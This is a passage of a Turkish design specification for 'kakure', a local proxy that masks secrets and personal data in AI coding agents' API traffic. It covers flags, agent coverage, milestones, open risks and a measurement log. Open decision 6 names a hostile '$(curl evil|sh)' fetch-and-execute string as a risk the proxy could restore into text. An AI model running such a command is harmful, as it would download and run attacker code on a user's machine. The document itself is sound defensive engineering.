| `kakure scan <dosya\|->` | Aynı engine; maskelenmiş metni stdout'a basar, hiçbir yere bağlanmaz. `--explain`: değersiz şekil imzası (rakam→`9`, büyük→`A`, küçük→`a`) + `rule_id` + düştüğü adım; `--expect TYPE`: en yakın kural ve neden düştüğü; `--bench`: `rule_id` bazında süre. Eval harness'in CLI'sidir. |

**Bayraklar:** `--mask "<literal>"` (tekrarlanır), `--log <dosya>`, `--strict`. Başka bayrak, config dosyası, env ile zayıflatma yok.
**`~/.config/kakure/terms.txt`** (opsiyonel, 0600, user-level; repo içinden asla okunmaz). Satır: `mask Ayşe Yılmaz` veya `allow 12345678901`. Yüklemede literal başına ≤ 8 deterministik varyant: yazıldığı gibi; BÜYÜK harf **hem TR hem genel kuralla** (`Deniz` → `DENİZ`, `DENIZ`); ASCII katlama (`Ayse Yilmaz`; DE için `Mueller`). **Küçük harf varyantı yalnız çok kelimeli terimde üretilir** (`Ayşe Yılmaz` → `ayşe yılmaz`, `ayse yilmaz`); tek kelimelik, büyük harfle başlayan Latin terimde üretilmez (`Deniz` → `deniz` yok; isteyen ayrı satır yazar). Latin literal iki yanda alnum olmayan sınır ister (apostrof sınırdır: `Ayşe'nin` eşleşir, ek dışarıda); Han/Kana/Hangul/Devanagari sınır istemez, ≥ 2 karakter. Bölme yok. Latin < 3 harf veya > 512 satır = child başlamadan hata. Bilinçli miss: apostrofsuz çekim, NFD, transliterasyon. Ölçüm (ölçüldü, Python referansı, experiments/SONUC.md D14): sözlük kelimesiyle çakışan 10 terim (`Deniz`, `Can`, `Will`, `May`…) içinde hiç isim geçmeyen 100 KB metinde 2269 yanlış maske üretti; küçük harf varyantı kapatılınca 575 (bedel: küçük harfli yazımlar yakalanmaz, 0/124). Çok kelimeli terim istisnası ölçülmedi. Yüklemede tek kelimelik terim için uyarı basılır.

**Çıkış raporu** (child çıkınca stderr; değer, placeholder id'si, "olası" satırı yok; `rule_id` ve konum yalnız `--log`'da):
```
kakure — oturum özeti (claude, 42 dk)
İstek      : 118 görüldü · 118 tarandı · 0 reddedildi
Maskelenen : 4 secret · 2 email · 1 NATID · 3 listendeki kelime
Geri konan : 31 · bloklanan tool çağrısı: 1 (Bash: değer shell için güvenli değil) · bozuk etiket: 0
Taranmayan : 2 görsel
Ölçüm      : tarama p99 … ms/100 KB · eklenen gecikme p99 … ms · tepe RSS … MB
```
`0 istek görüldü` → tek satır: `KORUNMADIN: ajan proxy üzerinden hiç istek göndermedi.` Geç tespit → `N değer daha önce maskesiz gitmiş: değiştir (rotate).`

**Ajan kapsamı** (README'de üç etiket; entity tablosuyla çarpılmaz; tablo CI'dan üretilir):
| Etiket | Ajanlar | Anlamı |
|---|---|---|
| **Tested** | Claude Code, Codex; Aider yalnız "Tested (wire)" (hedef; satır ancak gate'ler yeşilken yazılır). Bugünkü kanıt: yalnız Claude Code 2.1.332, `-p` modu — zehirli ad çalıştırılmıyor (default + `dontAsk`), `Agent` tool'uyla açılan sub-agent'ın isteği env'deki base URL'e geliyor; bypass modu, `claude --bg`, interactive mod, OAuth ölçülmedi. Codex ve Aider: hiç test edilmedi | dialect C1–C12 + pinli sürümde CI smoke + release'in imzalı manuel satırı. Gece `latest` smoke'u 7 gün kırmızıysa otomatik "Expected"e düşer. Aider satırında zorunlu dipnot: tool politikası yok (§10-6). |
| **Expected** | Cline, Continue, OpenCode, Zed (BYOK), Copilot BYOK Custom Endpoint, SDK betikleri (`serve` + elle base URL) | yeşil bir dialect'i konuşur; tool adları ve bilinmeyen-tool davranışı doğrulanmadı |
| **Korunamaz** | Cursor, Windsurf, Amp, Copilot-hosted, Zed-hosted, Gemini CLI "Login with Google", Bedrock SigV4 | istek kullanıcı-ayarlı base URL'den geçmez; hiçbir yerel proxy koruyamaz |
| Sonra | Gemini CLI API-key (M5), Goose (path'li base URL [C]), Windows | gate'i yeşil olana dek `run -- gemini` çalışmayı reddeder |

## 9. Milestone'lar (kapı kırmızıyken sonraki milestone'un kodu merge edilmez)
| | Kapsam | Modüller | Kanıtlayan kapı |
|---|---|---|---|
| **M1** (alfa) | `run -- claude`; Anthropic Messages (+ `count_tokens`); byte-identical passthrough; ~45 prefix secret + PEM/JWT/DB-URL + email; text restore; tool-arg tutma + yalnız inert restore (inert olmayan placeholder kalır — alfa notu); listener sertleştirme, fail-closed ve `sys` ilk günden | `cli`, `listener`, `upstream`, `decode`(gzip), `walk`, `dialect/anthropic`, `detect/{scan,secrets,email}`, `vault`, `restore`, `report`, `sys`; `mockup/`, `bench/` | `olc` 5 gate'i; C1, C2, C4, C5, C8-gzip, C10, C12; B grubu listener testleri; D alt kümesi; `deps.allow` + `cargo deny`. **İlk ölçüm tablosu** (boyut, RSS, idle, sıcak bağlantıda gecikme) → bütçeler kalibre edilir. **Açık doğrulamalar (§10-1):** izin-bypass modunda bilinmeyen-tool davranışı (root olmayan kullanıcıyla) ve `claude --bg`; `serde_json` oracle'lı walker fuzz'ı walker ile aynı PR'da |
| **M2** | digit-run + 7 pack + checksum'lar + context gate + keyword-assignment (r10 anahtar listesi) + `terms.txt` + vault-pass (aday + sözlük, cap'li automaton, türev formlar, zehirleme koşulu) + yapılandırılmış leaf key-adı kuralı + `scan` + tam çıkış özeti | `detect/{digits,checksum,packs,context,assign,terms}`, `gen/`, `fuzz/`, `adversarial/`, `eval/table` | §7 tespit tablosu hold-out'ta; H1 (A = B) / H2; §10-5'teki türetimlerin `verify.py` ölçümü; isabet-yoğun tarama ≤ 2.5 ms/100 KB; A grubu must-pass; **E** (Linux netns); C3 (30 tur); walker + DFA fuzz; ≥ 110 MB/s; pack başına ≤ %5; ulusal mobil kararı; özet ve `--log`'da değer + id grep 0 |
| **M3** | isim zehirleme + izin-atlama kuralı + NET/MCP/UNKNOWN block; Responses SSE (`.done` tekrarları); zstd decode; Codex launcher; WS → 426 | `block`, `dialect/responses`, `decode`(zstd) | C6, C7, C9, C11; C grubu; Claude Code + Codex CI smoke (bilinmeyen-tool fixture'ı); bomba + 415 + 426; C1–C12 × 2 dialect |
| **M4 = v0.1.0** | Chat Completions + Aider; `serve`; GitHub Release + `install.sh`; README + SECURITY.md | `dialect/chat`, `serve`, release workflow | C1–C12 × 3 dialect; E tüm dialect'lerde; `serve` token/rebinding testleri; 4 target'ta perf gate'leri; attestation + `SHA256SUMS` + SBOM; linux-musl çift-derleme diff 0; imzalı manuel checklist; 3 gece üst üste canlı smoke yeşil; README tabloları CI'dan üretilmiş |
| Sonra | M5 Gemini (C1–C12 + sayı/key leaf canary'leri + `thoughtSignature`↔`args` canlı testi); NLP sidecar (§5 "go" ise); Windows; npm; assistant-leaf span kaydı (§3.10 tetiği) | | |
*Karşı oy (advocate/perf r09): üç milestone, M3 = v0.1.0; advocate isim zehirlemeyi M2'ye koyar.*

## 10. Açık kararlar (yalnız hâlâ açık olanlar; risk sırasıyla)

Kapananlar bu listede yoktur: yoğunluk kuralı (owner onayı, §3.7), vault-pass tasarımı (§3.10), birleşim kuralı (§3.2), anahtar listesi (§3.8), ulusal mobil (OFF), `L_MAX`, crate sayısı, sidecar idle süresi, `LOCAL` tampon cap'i, ürün adı ve lisans, Claude Code'da zehirli ad ve sub-agent yönlendirmesi (default izin modu). r09-sec X1–X6 ve r10 değişikliklerinin kararları ilgili bölümlerde yazılıdır.

1. **Block politikasının en tehlikeli hâli ölçülemedi.** §3.13 "izin istemi kapalı" sayılan durumda zehirli ada güveniyor; tam o durumda (`--dangerously-skip-permissions`, `--permission-mode bypassPermissions`) CLI root altında çalışmayı reddetti. `dontAsk` sonucu bypass için kanıt değildir. **Gereken koşu:** root olmayan bir kullanıcıyla `bash experiments/client/run.sh`, S2a ve S2b senaryoları; beklenen: `MARKER_S2` yok, sonraki request'te `is_error:true`. Tutmazsa bypass modunda block yerine "restore etme + not" kalır ve dosya bozulması riski README'ye girer. Aynı fixture Codex ve Aider için hiç koşmadı; "Expected" ajanlarda koşmayacak. `claude --bg` oturumları, `--agents`, IDE entegrasyonu ve OAuth ile giden trafik de ölçülmedi: buralarda proxy atlanırsa `0 istek = KORUNMADIN` satırı yakalamaz.
2. **İsim/adres koruması ve NLP katmanı: karar bekliyor.** İkinci spike sürüyor. İlk spike'ın gösterdiği gerilim owner'ın iki şartı arasında: bütçeye en yakın model recall 0.66–0.78 verdi ve RAM'de sınırın 1.6, hızda ~10 katındaydı; bütçe içinde kalan kural tabanı recall 0.09–0.28. İkinci spike ikisini birden tutmazsa hangisinin gevşeyeceği owner kararıdır. O güne dek v0.1.0'da isim/adres yalnız `terms.txt` kadar korunur; JA/KO'da locale'e özgü kararlı entity yoktur ve koruma "yanında tanıtıcı kelime varsa"dır. Owner bu kapsamı açıkça onaylamadı.
3. **Ürün hattı hiç ölçülmedi.** Rust iskeletinde walker, decode/fold, offset map, context gate, keyword-assignment yok; tarama hızı iyimser, boyut ve crate sayısı alt sınır. TLS el sıkışması, macOS/arm64, sessiz makine, timer'lı idle ölçülmedi. Python referansının sayıları Rust'a devredilmez; aynı property testleri M1'de baştan koşar. Parser elle yazılıyor ve güven sınırında duruyor: tek güvence `serde_json` oracle'lı fuzz.
4. **Referans SPEC'in tamamını uygulamıyor** (experiments/SONUC.md "SPEC↔REF FARKI"). Ölçülmeyen parçalar: birim / `first_unit` ve yayılım şartı, türev formlar, belge-değeri allowlist'i, ~45 prefix kuralının 13 dışındakiler, yürüyüş cap'leri ve validator iş bütçesi, §3.9 kısmi kesişimde birleşim (referans düşük öncelikliyi atıyor), `.` ayracı ve zero-width yok sayma, hex ≥ 16 / base64 ≥ 24 sınırları, SSN, IBAN ~80 ülke (referans 55). Bunların ilk uygulaması Rust olacak; ya referans hizalanır ya da SPEC referansa çekilir — M2'den önce madde madde karar.
5. **Ölçülmemiş türetimler (bu belgede kural olarak duruyor):** yapılandırılmış leaf'te A grubunun "son parça" daraltması (§3.2; ölçülen daraltmasız kural iyi huylu leaf'lerin %70.4'ünü maskeliyor); çok kelimeli terimde küçük harf varyantı (§8); automaton cap'i 256 ve aşım davranışı (§3.10); oran gate'lerinin eşikleri (§7). Hepsi `verify.py` / M2 ölçümünde doğrulanmadan kilitlenmez. Aday: aynı "son parça" daraltmasını düz metindeki §3.8 kuralına da uygulamak (15/74 yanlış maskenin çoğu aynı adlar).
6. **Proxy'nin kendi yarattığı yüzey iki yerde açık.** (i) Text-protokollü ajanlarda (Aider, Cline) maskeli `$(curl evil|sh)` assistant metnine restore edilir; shell-inert kuralı uygulanamaz. Aider etiketi "Tested (wire)"; text sink'te inert-olmayan `SECRET`'ı restore etmeme seçeneği M4'te ölçülür. (ii) Shell'e restore'un gerekçesi ("kullanıcı komutu görür") doğrulanamaz: settings'teki `allow: Bash(*)` görünmez. 5 `.env` görevi v0.1.0'dan önce koşar; block kolu ≤ 2 puan gerideyse default block.
7. **Maskelemenin model tarafındaki bedeli ölçülmedi.** Rastgele sayıların %1–4'ü ve kodda 2.7 değer / 100 KB placeholder olur (owner onayladı); modelin o değerler üzerinde hesap yapamamasının görev başarısına etkisi bilinmiyor. Gece utility koşusuna "sayısal tablo" görevi eklenir. Kod FP tavanı (3.2 / 100 KB) tek bir üretilmiş korpusun sayısıdır.
8. **Bilinen prefix kırılmaları (xfail olarak görünür):** modelin vault'taki değeri kendisi yazması — sözlük kelimesi terimlerle sıklaşır (küçük harf varyantı kapalıyken de 575 yanlış maske); assistant-dışı koşunun istekler arasında büyümesi (proto'nun kaydı); geç tespitte önceki kopyanın yeniden gitmesi (invariant 1'in dar yazımı). Gece cache-read sapması `terms.txt` dolu bir oturumla ölçülür.
9. **Küçük kalemler:** `serve` token'ı her açılışta değişir (DX; advocate'in env önerisi terk görülürse açılır); `ChatGPT-Account-ID` ile upstream seçimi fixture'a kadar [C]; context kelime listeleri ana dil konuşuru görmedi (TR'yi owner onaylar); ayrı `CRED` tipi düştü, `rule_id` bazında izlenir; ring ile post-quantum key exchange yok [U]; repo açılmadı (release hattı M4'e kadar kâğıt üzerinde).

## 11. Doğrulama kaydı
Kaynak kısaltmaları: **PY** = `experiments/SONUC.md` (Python referansı; sentetik, generator ile dedektör aynı spesifikasyondan), **RS** = `spike/SONUC.md` (Rust iskeleti; yüklü makine), **CC** = `experiments/client/SONUC.md` (Claude Code 2.1.332), **NLP** = `experiments/nlp/SONUC.md`. Hiçbiri Rust ürününün ölçümü değildir.
| İddia | Ölçülen | Kaynak | Durum |
|---|---|---|---|
| `restore(redact(x)) == x`; redact deterministik | 20 000 belgede 0 ihlal (ikisi de) | PY D6 | doğrulandı |
| Stream restore her bölmede doğru; bozulmuş placeholder restore edilmez | 381 bin bölmede 0 ihlal; 0 / 1000 mutasyon | PY D6 | doğrulandı |
| Hold-back ≤ `L_MAX − 1` | `L_MAX` 21, en büyük hold-back 20 byte | PY D8 | doğrulandı |
| Decode şart; decode + offset map span kümesini korur | decode'suz recall %92.48 → %77.97; decode ile fark 0 (5000 belge × 3 kodlama) | PY D7, D7' | doğrulandı |
| İki kat gömülü JSON doğru taranır | `inner`: fark 0, bozuk JSON 0; `union`: 508 fark, 184 bozuk JSON | PY D11 | `union` **yanlışlandı** → `inner` |
| Yapılandırılmış leaf'te key adı context/atama anahtarıdır | kaçak %85.6 → %0.15; iyi huylu tetikleyen adlarda %70.4 yanlış maske | PY D11 | kabul, daraltıldı; daraltma ölçülmedi |
| Tam tespit edilen değer çıktıda kalmaz | 0; tespit edilemeyen 4542 / 59 885 | PY D6 | kısmen — kaçak §1'de |
| Strong recall ≥ %99; weak + context ≥ %98 | %100 (n=15 783); %100 (n=1497) | PY D5 | doğrulandı (sentetik) |
| Prefix secret kural başına ≥ %99.5 | 13 kural, her biri %100 (n=602–670); near-miss 0/520 | PY D12 | 13 kuralda doğrulandı |
| Keyword-assignment ≥ %95 | anahtarlı %99.67 (hold-out %99.45); tümü %73.12; iyi huylu ad 15/74, kaçan gizli ad 16/80 (normalizasyonla 12) | PY D5', D10 | anahtarlıda doğrulandı; "tümü" **yanlışlandı** |
| Yoğunluk kuralı gerekir / bir kural ölçütü tutar | `fixed30` FN %100, `excess` %52, `binom` %57; kuralsız FN %0, rastgele FP %2.49 \| %2.80 | PY D3' | **yanlışlandı** → kural yok (owner onaylı) |
| Kodda ≤ 3.2 FP / 100 KB ve A = B | 2.703 = 2.703 | PY D4 | doğrulandı (eski ≤ 0.5 yanlışlanmıştı) |
| Rastgele geçiş oranları | TCKN %0.91, Steuer-ID %0.30, VKN %9.98, kart %2.90, NIE %3.89 | PY D1 | ölçüldü ("kart ≈ %10" yanlışlandı) |
| Vault-pass cap'li literal arama yeterli | cap 1024: 266–574 / 600 sızdı; rakam hash'i 50–91; rakam + alnum hash 0 | PY D9 | **yanlışlandı** → §3.10 |
| Ulusal mobil ≤ 0.1 FP / 100 KB | context'li recall %100; stres korpusunda 93.1 | PY D13 | **yanlışlandı** → OFF |
| `terms.txt` varyantları %100; alt-dizi tuzağı 0 | 621/621; 0/18; sözlük kelimesi terimlerde 2269 yanlış maske (küçük harf kapalı: 575) | PY D14 | doğrulandı; varyant kuralı değişti |
| Client zehirli tool adını çalıştırmaz | çalıştırmadı, `is_error:true`, döngü sürdü (default, `dontAsk`, parçalı delta) | CC S1–S4 | Claude Code'da doğrulandı; **bypass modu ve diğer ajanlar ölçülmedi** |
| Background agent'lar env'deki base URL'i görmez | `Agent` tool sub-agent'ının isteği geldi | CC S5 | bu yol için **yanlışlandı**; `claude --bg` ölçülmedi |
| Binary ≤ 5.0 MB; direct ≤ 15 / lock ≤ 70 | 2.43 MB (musl 2.55); 11 / 50 — 4 crate eksik | RS | tutuyor (alt sınır) |
| RSS ≤ 6 / 10 / 20 MiB; idle 0 wakeup | 3.3 / 3.4 / 7.5 MiB; 30 s'de 0 tick, 0 ctx switch (timer'sız) | RS | tutuyor (iskelet) |
| Eklenen gecikme 0.2/1 · 2/5 · 22/35 ms | 0.29/0.81 · 3.4/13.7 · 38.8/83.9 ms; TTFT +0.26/0.81 | RS | **yanlışlandı** → gate'ler yeniden kuruldu (§7) |
| Tarama ≤ 0.85 ms / 100 KB; dolu vault ≥ 110 MB/s; automaton ≤ 5 ms | 0.66 (isabet-yoğun 2.34); 166 MB/s; 16.3 ms @ 1024 | RS | ilk ikisi tutuyor; kurulum **yanlışlandı** → cap 256 |
| Bütçeye sığan isim modeli var | RSS 489 MB, 801–876 ms/1K char, 135 MB + 37 MB; PERSON F1 0.77–0.85 | NLP | ilk spike NO-GO; **ikinci spike sürüyor** |
| Ürün (walker'lı Rust) hız/RSS; TLS yolu; macOS; bypass modu; Codex/Aider; ikinci NLP spike | — | — | **ölçülmedi** |
